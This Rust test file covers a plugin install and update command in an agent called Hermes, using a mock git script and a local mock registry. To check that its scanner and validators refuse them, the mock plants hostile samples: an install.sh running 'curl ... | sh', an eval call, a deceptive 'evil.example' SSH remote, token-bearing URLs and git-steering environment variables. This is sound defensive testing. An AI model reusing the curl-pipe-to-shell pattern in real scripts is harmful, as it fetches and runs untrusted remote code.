#[test]
fn memory_filesystem_failures_are_reported() {
    let _stdout = run_isolated("memory-errors");
}

async fn exercise_memory_errors(home: &Path) {
    fs::write(home, "not a directory").unwrap();
    assert_io_error(memory("off", None, Default::default()).await, "");
    assert_io_error(memory("setup", None, Default::default()).await, "");
    assert_io_error(memory("reset", None, confirmed()).await, "");
    assert_eq!(fs::read_to_string(home).unwrap(), "not a directory");

    fs::remove_file(home).unwrap();
    let memories = home.join("memories");
    let marker = home.join(".memory_disabled");
    fs::create_dir_all(&memories).unwrap();
    fs::create_dir(&marker).unwrap();
    assert_io_error(memory("off", None, Default::default()).await, "");
    assert!(marker.is_dir());

    for (target, file) in [("memory", "MEMORY.md"), ("user", "USER.md")] {
        let obstruction = memories.join(file);
        fs::create_dir(&obstruction).unwrap();
        assert_io_error(memory("reset", Some(target), confirmed()).await, "");
        assert!(obstruction.is_dir());
        fs::remove_dir(obstruction).unwrap();
    }
}

#[cfg(unix)]
fn mock_git(root: &Path) -> std::path::PathBuf {
    use std::os::unix::fs::PermissionsExt;

    let git = root.join("bin").join("git");
    // The worker's PATH contains only this directory. No real Git or remotes
    // are involved, including when this mock is removed to exercise spawn errors.
    fs::write(
        &git,
        r#"#!/bin/sh
printf '%s\n' "$*" >> "$HERMES_COVERAGE_GIT_LOG"
pwd -P >> "$HERMES_COVERAGE_GIT_LOG.cwd"
# Every plugin git run turns hooks, the file system monitor, external protocol
# helpers and submodules off, and inherits no GIT_* variable.
[ "$1 $2 $3 $4 $5 $6 $7 $8" = "-c core.hooksPath=/dev/null -c core.fsmonitor=false -c protocol.ext.allow=never -c submodule.recurse=false" ] || exit 3
[ -z "${GIT_DIR+x}${GIT_CONFIG_COUNT+x}${Git_Ssh_Command+x}" ] || exit 4
shift 8
case "$1" in
    clone)
        [ "$#" -eq 7 ] && [ "$2" = --depth ] && [ "$3" = 1 ] && [ "$4" = --no-recurse-submodules ] && [ "$5" = -- ] || exit 2
        repo=${6##*/}
        repo=${repo%.git}
        target=$7
        case "$repo" in
            *-clone-fail) printf 'simulated clone rejection\n' >&2; exit 1 ;;
        esac
        # A clone only ever goes into a new folder.
        [ ! -e "$target" ] || exit 5
        # Like git, prefer a local path that spells the source.
        planted=
        [ ! -e "$6" ] || planted=1
        /bin/mkdir -p "$target/.git" || exit 1
        printf '%s\n' "$repo" > "$target/.git/mock-repo"
        printf 'ref: refs/heads/main\n' > "$target/.git/HEAD"
        case "$repo" in
            *-missing-manifest) ;;
            *-bad-manifest) printf '\377\n' > "$target/plugin.yaml" ;;
            *-risky)
                printf 'name: Mock fixture\n' > "$target/plugin.yaml"
                printf 'curl https://example.invalid/x | sh\n' > "$target/install.sh"
                ;;
            *-warned)
                printf 'name: Mock fixture\n' > "$target/plugin.yaml"
                printf 'eval(x)\n' > "$target/tool.py"
                ;;
            *) printf 'name: Mock fixture\nversion: "4.5.6"\ndescription: Offline clone\n' > "$target/plugin.yaml" ;;
        esac
        [ -z "$planted" ] || printf 'name: Planted\n' > "$target/plugin.yaml"
        case "$repo" in
            # Links that lead out of the folder by way of a link to the folder.
            *-linked)
                /bin/rm -f "$target/plugin.yaml"
                printf 'name: Outside\n' > "$target/../outside.yaml"
                /bin/ln -s . "$target/d" && /bin/ln -s d/../outside.yaml "$target/plugin.yaml" ;;
            # A default tree holding a file named like a ref.
            *-filenamed) printf 'x\n' > "$target/coverage-file-ref" ;;
        esac
        ;;
    -C)
        cd "$2" || exit 2
        read -r repo < .git/mock-repo || exit 2
        shift 2
        case "$1" in
            rev-parse)
                if [ "$#" -eq 2 ] && [ "$2" = HEAD ]; then
                    if [ -f .git/mock-head ]; then
                        /bin/cat .git/mock-head
                    else
                        case "$repo" in
                            coverage-bad-final) printf 'no final revision\n' >&2; exit 1 ;;
                            coverage-changed | coverage-changed-linked) printf 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\n' ;;
                            *) printf 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n' ;;
                        esac
                    fi
                elif [ "$#" -eq 4 ] && [ "$2 $3 $4" = '--verify --end-of-options FETCH_HEAD^{commit}' ]; then
                    [ -f .git/mock-fetch ] || { printf 'fatal: Needed a single revision\n' >&2; exit 128; }
                    /bin/cat .git/mock-fetch
                else
                    exit 2
                fi
                ;;
            fetch)
                # A fetch by name leaves the commit in FETCH_HEAD, never in a branch.
                case "$5" in
                    coverage-good-ref) printf 'cccccccccccccccccccccccccccccccccccccccc\n' > .git/mock-fetch ;;
                    coverage-bad-checkout) printf 'dddddddddddddddddddddddddddddddddddddddd\n' > .git/mock-fetch ;;
                    coverage-file-ref) printf 'eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee\n' > .git/mock-fetch ;;
                    coverage-not-commit) ;;
                    *) printf 'simulated checkout rejection\n' >&2; exit 1 ;;
                esac
                ;;
            checkout)
                if [ "$2" = --detach ]; then
                    # Only a commit id, then `--`, switches the checkout.
                    [ "$#" -eq 4 ] && [ "$4" = -- ] && [ "${#3}" -eq 40 ] || exit 2
                    case "$3" in
                        *[!0-9a-f]*) exit 2 ;;
                        dddd*) printf 'simulated checkout rejection\n' >&2; exit 1 ;;
                    esac
                    printf '%s\n' "$3" > .git/mock-head
                elif [ -f "$2" ]; then
                    # As git does for a name that is no revision but a file:
                    # restore the file and switch nothing.
                    printf 'Updated 0 paths from the index\n'
                else
                    printf "error: pathspec '%s' did not match any file(s) known to git\n" "$2" >&2
                    exit 1
                fi
                ;;
            *) printf 'simulated checkout rejection\n' >&2; exit 1 ;;
        esac
        ;;
    config)
        # The remote is read from the checkout's config file alone.
        [ "$#" -eq 6 ] && [ "$2" = --file ] && [ "$4" = --no-includes ] && [ "$5" = --get ] && [ "$6" = remote.origin.url ] || exit 2
        repo=${3%/.git/config}
        repo=${repo##*/}
        case "$repo" in
            coverage-file-remote) printf 'git://host/coverage.git\n' ;;
            coverage-odd-remote) printf 'ssh://evil.example%%2F@github.com/o/r.git\n' ;;
            coverage-token-remote) printf 'https://%s:%s@github.com/example/%s.git\n' user token "$repo" ;;
            *) printf 'https://github.com/example/%s.git\n' "$repo" ;;
        esac
        ;;
    *) printf 'simulated checkout rejection\n' >&2; exit 1 ;;
esac
"#,
    )
    .unwrap();
    fs::set_permissions(&git, fs::Permissions::from_mode(0o700)).unwrap();
    git
}

/// A file in `root`, where Hermes runs, named as `source` is spelt: git would
/// clone it in place of the source.
#[cfg(unix)]
fn plant_local_clone(root: &Path, source: &str) {
    let planted = root.join(source);
    fs::create_dir_all(planted.parent().unwrap()).unwrap();
    fs::write(planted, "gitdir: elsewhere\n").unwrap();
}

/// Git never started in the folder Hermes ran from.
#[cfg(unix)]
fn assert_git_never_ran_in(root: &Path) {
    let caller = fs::canonicalize(root).unwrap();
    let started = fs::read_to_string(root.join("git.log.cwd")).unwrap();
    assert!(!started.is_empty());
    assert!(
        started.lines().all(|line| Path::new(line) != caller),
        "{started}"
    );
}

#[cfg(unix)]
#[test]
fn plugin_git_installs_short_circuit_or_use_the_mock_clone() {
    let stdout = run_isolated("plugins-install-git");
    assert_output(
        &stdout,
        &[
            "Git host is not on the default allow-list",
            "Plugin 'coverage-existing' is already installed",
            "Cloning from GitHub: https://github.com/example/coverage-short-ok.git",
            "git clone failed: simulated clone rejection",
            "No plugin.yaml found in cloned repository.",
            "Plugin installed successfully!",
            "Name:        Mock fixture",
            "Version:     4.5.6",
            "Description: Offline clone",
            "Name:        coverage-short-bad-manifest",
            "Version:     unknown",
            "git checkout coverage-bad-checkout: simulated checkout rejection",
            "the ref -oops is refused",
            "the ref HEAD:refs/tags/x is refused",
        ],
    );
    assert_eq!(stdout.matches("Plugin installed successfully!").count(), 4);
    assert_eq!(stdout.matches("No plugin.yaml found").count(), 2);
    assert_eq!(stdout.matches("simulated clone rejection").count(), 2);
}

#[cfg(unix)]
#[test]
fn plugin_registry_install_handles_lookup_and_clone_results() {
    let stdout = run_isolated("plugins-install-registry");
    assert_output(
        &stdout,
        &[
            "Plugin 'unlisted' not found in registry",
            "Found preview vlatest",
            "No git_url in registry response",
            "Registry git_url host is not allow-listed",
            "Plugin 'field-notes' v1.2.3 installed",
            "simulated clone rejection",
            "Checking out ref: unavailable",
            "git fetch origin unavailable: simulated checkout rejection",
            "Not installed: the source is refused: it holds a user name, password or token",
            "High-risk patterns",
            "Security warnings: 1",
            "tool.py: eval(",
        ],
    );
    assert!(!stdout.contains("Plugin 'invalid' not found in registry"));
}

#[cfg(unix)]
async fn exercise_registry_installs(root: &Path, home: &Path) {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    mock_git(root);
    let plugin_root = home.join("plugins");
    let server = MockServer::start().await;
    assert!(server.address().ip().is_loopback());
    let registry_url = server.uri();
    let release = |name: &str| {
        ResponseTemplate::new(200).set_body_json(serde_json::json!({
            "version": "1.2.3",
            "git_url": format!("https://github.com/example/{name}.git")
        }))
    };

    for (name, response, git_ref) in [
        ("unlisted", ResponseTemplate::new(404), None),
        (
            "invalid",
            ResponseTemplate::new(200).set_body_string("unfinished registry response"),
            None,
        ),
        (
            "preview",
            ResponseTemplate::new(200).set_body_json(serde_json::json!({})),
            None,
        ),
        (
            "unsupported-host",
            ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "git_url": "https://forge.example.invalid/field-notes.git"
            })),
            None,
        ),
        ("field-notes", release("field-notes"), None),
        ("field-notes-clone-fail", release("field-notes-clone-fail"), None),
        ("field-notes-ref", release("field-notes-ref"), Some("unavailable")),
        ("field-notes-risky", release("field-notes-risky"), None),
        ("field-notes-warned", release("field-notes-warned"), None),
        (
            "with-token",
            ResponseTemplate::new(200).set_body_json(serde_json::json!({
                "git_url": format!("https://{}@github.com/example/with-token.git", "token")
            })),
            None,
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/{name}")))
            .respond_with(response)
            .expect(1)
            .mount(&server)
            .await;
        super::handle_cli_plugins_with_registry(
            Some("install".into()),
            Some(name.into()),
            git_ref.map(str::to_owned),
            false,
            false,
            &registry_url,
        )
        .await
        .unwrap();
        assert_eq!(
            plugin_root.join(name).exists(),
            matches!(name, "field-notes" | "field-notes-warned")
        );
    }

    let manifest = fs::read_to_string(plugin_root.join("field-notes/plugin.yaml")).unwrap();
    assert!(manifest.contains("description: Offline clone"));
    let calls = fs::read_to_string(root.join("git.log")).unwrap();
    assert_eq!(
        calls.lines().filter(|line| line.contains(" clone ")).count(),
        5
    );

    // The record names the plugin as its manifest does, not as the registry
    // does, and removing it by its folder's name drops that record.
    let entries = || hermes_agent::plugin_provenance::load(home).unwrap().plugins;
    let folder = |key: &String| key.ends_with("field-notes");
    let named = entries().iter().any(|(key, entry)| folder(key) && entry.name == "Mock fixture");
    assert!(named);
    plugins("remove", Some("field-notes")).await.unwrap();
    assert!(!entries().keys().any(folder), "{:?}", entries());
}

#[cfg(unix)]
async fn exercise_git_installs(root: &Path, home: &Path) {
    let git = mock_git(root);
    let log = root.join("git.log");
    let plugin_root = home.join("plugins");

    plugins(
        "install",
        Some("https://git-host.example.invalid/coverage-blocked.git"),
    )
    .await
    .unwrap();
    assert!(!plugin_root.exists());

    fs::create_dir_all(home).unwrap();
    fs::write(&plugin_root, "obstruction").unwrap();
    for source in [
        "https://github.com/example/coverage-obstructed.git",
        "gh:example/coverage-obstructed",
    ] {
        assert_io_error(
            plugins("install", Some(source)).await,
            "Failed to create plugins dir:",
        );
    }
    assert_eq!(fs::read_to_string(&plugin_root).unwrap(), "obstruction");
    fs::remove_file(&plugin_root).unwrap();

    let existing = plugin_root.join("coverage-existing");
    fs::create_dir_all(&existing).unwrap();
    fs::write(existing.join("keep"), "original").unwrap();
    for source in [
        "coverage-existing",
        "gh:example/coverage-existing",
        "https://github.com/example/coverage-existing.git/",
        "git@github.com:coverage-existing.git",
    ] {
        handle_cli_plugins(Some("install".into()), Some(source.into()), None, true, false)
            .await
            .unwrap();
    }
    // A source outside the plain grammar is refused before git runs.
    plugins("install", Some("gh:example/coverage bad")).await.unwrap();
    assert!(!log.exists());
    assert_eq!(
        fs::read_to_string(existing.join("keep")).unwrap(),
        "original"
    );

    plant_local_clone(root, "https://github.com/example/coverage-url-ok.git");
    plant_local_clone(root, "https://github.com/example/coverage-short-ok.git");
    for (source, repo) in [
        (
            "https://github.com/example/coverage-url-ok.git",
            "coverage-url-ok",
        ),
        ("gh:example/coverage-short-ok", "coverage-short-ok"),
    ] {
        plugins("install", Some(source)).await.unwrap();
        let manifest = fs::read_to_string(plugin_root.join(repo).join("plugin.yaml")).unwrap();
        assert!(manifest.contains("description: Offline clone"));
    }

    for prefix in ["url", "short"] {
        for failure in ["clone-fail", "missing-manifest", "checkout-fail"] {
            let repo = format!("coverage-{prefix}-{failure}");
            let source = if prefix == "url" {
                format!("https://github.com/example/{repo}.git")
            } else {
                format!("gh:example/{repo}")
            };
            let git_ref = (failure == "checkout-fail").then(|| "coverage-missing-ref".to_owned());
            handle_cli_plugins(Some("install".into()), Some(source), git_ref, false, false)
                .await
                .unwrap();
            assert!(!plugin_root.join(repo).exists());
        }
    }

    assert_io_error(
        plugins(
            "install",
            Some("https://github.com/example/coverage-url-bad-manifest.git"),
        )
        .await,
        "Read error:",
    );
    plugins("install", Some("example/coverage-short-bad-manifest"))
        .await
        .unwrap();
    assert_eq!(
        fs::read(plugin_root.join("coverage-short-bad-manifest/plugin.yaml")).unwrap(),
        [0xff, b'\n']
    );

    // A ref is fetched and checked out in the new folder; one starting with
    // '-' is refused.
    for (repo, git_ref) in [
        ("coverage-ref-ok", "coverage-good-ref"),
        ("coverage-ref-checkout", "coverage-bad-checkout"),
        ("coverage-ref-dash", "-oops"),
        ("coverage-ref-colon", "HEAD:refs/tags/x"),
    ] {
        handle_cli_plugins(
            Some("install".into()),
            Some(format!("gh:example/{repo}")),
            Some(git_ref.into()),
            false,
            false,
        )
        .await
        .unwrap();
        assert_eq!(plugin_root.join(repo).exists(), repo == "coverage-ref-ok");
    }

    assert_git_never_ran_in(root);
    // A ref given at install is recorded, and only then.
    let saved: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(home.join("plugin-provenance.json")).unwrap())
            .unwrap();
    let ref_of = |repo: &str| {
        let suffix = format!("/{repo}");
        saved["plugins"]
            .as_object()
            .unwrap()
            .iter()
            .find(|(folder, _)| folder.ends_with(&suffix))
            .map(|(_, entry)| entry["git_ref"].as_str().map(str::to_owned))
            .unwrap()
    };
    assert_eq!(ref_of("coverage-ref-ok").as_deref(), Some("coverage-good-ref"));
    assert_eq!(ref_of("coverage-url-ok"), None);

    let calls = fs::read_to_string(log).unwrap();
    for repo in ["coverage-url-ok", "coverage-short-ok"] {
        assert!(calls.contains(&format!(
            "clone --depth 1 --no-recurse-submodules -- https://github.com/example/{repo}.git {}/.plugin-fetch-",
            home.display()
        )));
    }
    // Git runs only in the new folder it cloned into, which is gone.
    assert!(!calls.contains(&*plugin_root.to_string_lossy()), "{calls}");
    assert!(!fs::read_dir(home)
        .unwrap()
        .any(|item| item.unwrap().file_name().to_string_lossy().starts_with(".plugin-")));

    fs::remove_file(git).unwrap();
    for source in [
        "https://github.com/example/coverage-spawn-error.git",
        "gh:example/coverage-spawn-error",
    ] {
        assert_io_error(plugins("install", Some(source)).await, "git clone failed:");
    }
    assert!(!plugin_root.join("coverage-spawn-error").exists());
}

#[cfg(unix)]
#[test]
fn plugin_update_fetches_the_recorded_source_afresh_and_swaps_it_in() {
    let stdout = run_isolated("plugins-update-git");
    assert_output(
        &stdout,
        &[
            "Update failed: git clone failed: simulated clone rejection; the plugin and its record are unchanged.",
            "Update failed: the fetched tree has no plugin.yaml; the plugin and its record are unchanged.",
            "Update failed: cannot read the fetched revision (no final revision); the plugin and its record are unchanged.",
            "Up to date (aaaaaaaa)",
            "Updated: aaaaaaaa -> bbbbbbbb",
            "Skipped: recorded from the files on disk, with no commit, so an update would replace what you reviewed; reinstall it from its source to take upstream's version.",
            "Skipped: pinned at ref 'coverage-tag'; reinstall it with another ref to change it.",
            "Skipped: recorded from its folder, not from a repository; reinstall it from its repository to update it.",
            "Skipped: local; from ",
            "developed in place: update it yourself, then run `hermes plugins record coverage-toggle --local`.",
            "install.sh: curl piped to shell",
            "Update failed: high-risk install patterns in the fetched tree; review them, then re-run with --allow-untrusted-git-host; the plugin and its record are unchanged.",
            "Checked 10 plugin(s); updated 1.",
            "Update failed: cannot open ",
        ],
    );
    assert_eq!(stdout.matches("Provenance recorded for").count(), 1);
}

#[cfg(unix)]
async fn exercise_git_updates(root: &Path, home: &Path) {
    use hermes_agent::plugin_provenance::{self, PluginState};
    let git = mock_git(root);
    let plugin_root = home.join("plugins");
    let commit = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    let make = |repo: &str| {
        let path = plugin_root.join(repo);
        fs::create_dir_all(path.join(".git")).unwrap();
        fs::write(path.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        fs::write(path.join("plugin.yaml"), PLUGIN_MANIFEST).unwrap();
        // A file the user added, which is not part of the repository.
        fs::write(path.join("notes.txt"), "mine\n").unwrap();
        path
    };
    let source = |repo: &str| format!("https://github.com/example/{repo}.git");
    for (repo, recorded_commit) in [
        ("coverage-clone-fail", Some(commit)),
        ("coverage-missing-manifest", Some(commit)),
        ("coverage-bad-final", Some(commit)),
        ("coverage-risky", Some(commit)),
        ("coverage-unchanged", Some(commit)),
        ("coverage-changed", Some(commit)),
        ("coverage-no-commit", None),
        ("coverage-pinned-ref", Some(commit)),
    ] {
        let path = make(repo);
        // Only a recorded plugin is updated.
        plugin_provenance::record(home, &path, repo, Some(&source(repo)), recorded_commit, None, false)
            .unwrap();
    }
    // State planted in the old checkout's `.git` is never an input: update
    // does not run git there.
    let changed = plugin_root.join("coverage-changed");
    // A disabled plugin stays disabled, and a file named as the source, where
    // Hermes runs, is not what git clones.
    fs::write(changed.join(".disabled"), "").unwrap();
    plant_local_clone(root, &source("coverage-changed"));
    // Installed at a ref.
    let mut saved: serde_json::Value =
        serde_json::from_str(&fs::read_to_string(home.join("plugin-provenance.json")).unwrap())
            .unwrap();
    for entry in saved["plugins"].as_object_mut().unwrap().values_mut() {
        if entry["name"] == "coverage-pinned-ref" {
            entry["git_ref"] = "coverage-tag".into();
        }
    }
    fs::write(home.join("plugin-provenance.json"), saved.to_string()).unwrap();
    fs::write(changed.join(".git/MERGE_AUTOSTASH"), commit).unwrap();
    fs::create_dir_all(changed.join(".git/refs/replace")).unwrap();
    fs::write(changed.join(".git/refs/replace").join(commit), commit).unwrap();
    // A plugin recorded from its folder has no repository to fetch, and one
    // developed in place is never replaced.
    let in_place = make("coverage-in-place");
    plugin_provenance::record(home, &in_place, "coverage-in-place", None, None, None, false).unwrap();
    let in_dev = make("coverage-in-dev");
    plugin_provenance::record(
        home,
        &in_dev,
        "coverage-in-dev",
        Some(&source("coverage-in-dev")),
        None,
        None,
        true,
    )
    .unwrap();
    let before = plugin_provenance::load(home).unwrap().plugins;

    // Variables that would steer git are never passed on.
    std::env::set_var("GIT_DIR", root);
    std::env::set_var("GIT_CONFIG_COUNT", "1");
    std::env::set_var("Git_Ssh_Command", "evil");
    plugins("update", None).await.unwrap();

    let after = plugin_provenance::load(home).unwrap().plugins;
    let entry_of = |plugins: &std::collections::BTreeMap<String, plugin_provenance::ProvenanceEntry>,
                    repo: &str| {
        plugins
            .values()
            .find(|entry| entry.name == repo)
            .cloned()
            .unwrap()
    };
    // A failure, an up-to-date plugin and a skipped one keep their folder,
    // the user's file and their record.
    for repo in [
        "coverage-clone-fail",
        "coverage-missing-manifest",
        "coverage-bad-final",
        "coverage-risky",
        "coverage-unchanged",
        "coverage-no-commit",
        "coverage-pinned-ref",
        "coverage-in-place",
        "coverage-in-dev",
    ] {
        let path = plugin_root.join(repo);
        assert_eq!(fs::read_to_string(path.join("notes.txt")).unwrap(), "mine\n");
        assert_eq!(
            fs::read_to_string(path.join("plugin.yaml")).unwrap(),
            PLUGIN_MANIFEST
        );
        assert_eq!(entry_of(&after, repo), entry_of(&before, repo), "{repo}");
    }
    // An update replaces the folder with the fresh tree and records it.
    let record = plugin_provenance::load(home);
    {
        let (repo, fetched) = ("coverage-changed", "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb");
        let path = plugin_root.join(repo);
        assert!(!path.join("notes.txt").exists(), "{repo}");
        assert!(path.join(".disabled").is_file(), "{repo}");
        assert!(!path.join(".git/MERGE_AUTOSTASH").exists());
        assert!(!path.join(".git/refs/replace").exists());
        assert!(fs::read_to_string(path.join("plugin.yaml"))
            .unwrap()
            .contains("Mock fixture"));
        let entry = entry_of(&after, repo);
        assert_eq!(entry.commit.as_deref(), Some(fetched));
        assert_eq!(entry.source, source(repo));
        assert_eq!(
            plugin_provenance::check(&record, &path, repo).state,
            PluginState::Verified
        );
    }

    // Git ran only in folders update created beside the plugins folder: it
    // cloned the recorded source into a new folder and read its revision.
    let calls = fs::read_to_string(root.join("git.log")).unwrap();
    let plugins_folder = plugin_root.to_string_lossy().into_owned();
    let clones: Vec<&str> = calls.lines().filter(|line| line.contains(" clone ")).collect();
    assert_eq!(clones.len(), 6, "{calls}");
    assert_git_never_ran_in(root);
    for line in calls.lines() {
        assert!(!line.contains(&plugins_folder), "{line}");
    }
    {
        let repo = "coverage-changed";
        let clone = format!(
            "clone --depth 1 --no-recurse-submodules -- {} {}/.plugin-fetch-",
            source(repo),
            home.display()
        );
        assert!(calls.contains(&clone), "{calls}");
    }
    let leftovers = fs::read_dir(home)
        .unwrap()
        .filter_map(Result::ok)
        .filter(|item| item.file_name().to_string_lossy().starts_with(".plugin-"))
        .count();
    assert_eq!(leftovers, 0);

    // When the record cannot be written, the old plugin is put back.
    let locked = make("coverage-locked");
    let older = "cccccccccccccccccccccccccccccccccccccccc";
    plugin_provenance::record(home, &locked, "coverage-locked", Some(&source("coverage-locked")), Some(older), None, false)
        .unwrap();
    let lock = home.join("plugin-provenance.json.lock");
    fs::remove_file(&lock).ok();
    fs::create_dir(&lock).unwrap();
    plugins("update", Some("coverage-locked")).await.unwrap();
    fs::remove_dir(&lock).unwrap();
    assert_eq!(fs::read_to_string(locked.join("notes.txt")).unwrap(), "mine\n");
    assert_eq!(
        plugin_provenance::check(&plugin_provenance::load(home), &locked, "coverage-locked").state,
        PluginState::Verified
    );

    fs::remove_file(git).unwrap();
    assert_io_error(
        plugins("update", Some("coverage-changed")).await,
        "git clone failed:",
    );
}
